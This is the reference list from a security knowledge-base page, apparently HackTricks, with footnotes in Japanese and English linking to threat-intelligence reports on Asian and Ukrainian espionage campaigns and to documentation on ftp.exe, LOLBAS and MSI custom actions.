- [11] [Cisco Talos – UAT-11587の配信チェーンとAntinoバックドア](https://blog.talosintelligence.com/china-nexus-uat-11587-targets-government-and-policy-organizations-across-asia-with-antino-backdoor/)
- [12] [FortiGuard Labs - BITTERがPapRATで武器庫を拡充](https://www.fortinet.com/blog/threat-research/bitter-expands-its-arsenal-with-paprat)
- [13] [Microsoft Learn - ftpコマンド](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/ftp)
- [14] [LOLBAS - Ftp.exe](https://lolbas-project.github.io/lolbas/Binaries/Ftp/)
- [15] [Microsoft Learn - カスタムアクションタイプ2](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-type-2)
- [16] [Microsoft Learn - カスタム アクションの戻り値の処理オプション](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-return-processing-options)
- [17] [Virus Bulletin - ゴルバッグ：国境にいるオーク（ホワイトペーパー）](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [18] [ESET Research - ゴルバッグ：ウクライナから情報を収集する国境のオーク](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)

{{#include ../../banners/hacktricks-training.md}}
